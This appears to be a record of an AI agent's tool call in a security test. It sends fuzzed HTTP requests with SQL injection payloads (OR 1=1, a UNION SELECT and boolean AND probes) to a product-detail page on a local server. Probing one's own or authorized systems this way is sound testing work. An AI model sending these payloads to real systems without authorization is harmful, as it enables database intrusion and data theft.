# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"fuzztag":true,"max-requests":4,"packet":"GET /sku_product_detail.php?id={{params(p)}} HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nUser-Agent: Mozilla/5.0\r\n\r\n","variables":{"p":["1%20OR%201=1","1%20union%20select%201,2,3,4,5,6--%20-","1%20AND%201=1","1%20AND%201=2"]}},"identifier":"detail_sqli_encoded"}
```

